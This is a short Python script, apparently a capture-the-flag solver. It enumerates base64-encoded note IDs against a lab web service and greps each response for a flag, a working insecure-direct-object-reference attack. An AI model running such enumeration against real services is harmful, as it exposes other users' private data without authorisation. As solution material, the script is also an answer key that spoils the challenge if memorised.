#!/usr/bin/env python3
import base64, os, re, sys, urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
# determine target
target = os.environ.get('TARGET', 'http://100.74.189.55:31001')

# enumerate a reasonable range
for nid in range(1000, 1100):
    enc = base64.urlsafe_b64encode(str(nid).encode()).decode()
    url = f"{target}/note?id={enc}"
    try:
        req = urllib.request.Request(url, headers={'User-Agent':'solver'})
        resp = urllib.request.urlopen(req, timeout=10)
        body = resp.read().decode(errors='ignore')
    except Exception:
        continue
    m = re.search(r'flag\{[^}]+\}', body)
    if m:
        print(m.group(0))
        sys.exit(0)

print('not found')
sys.exit(1)
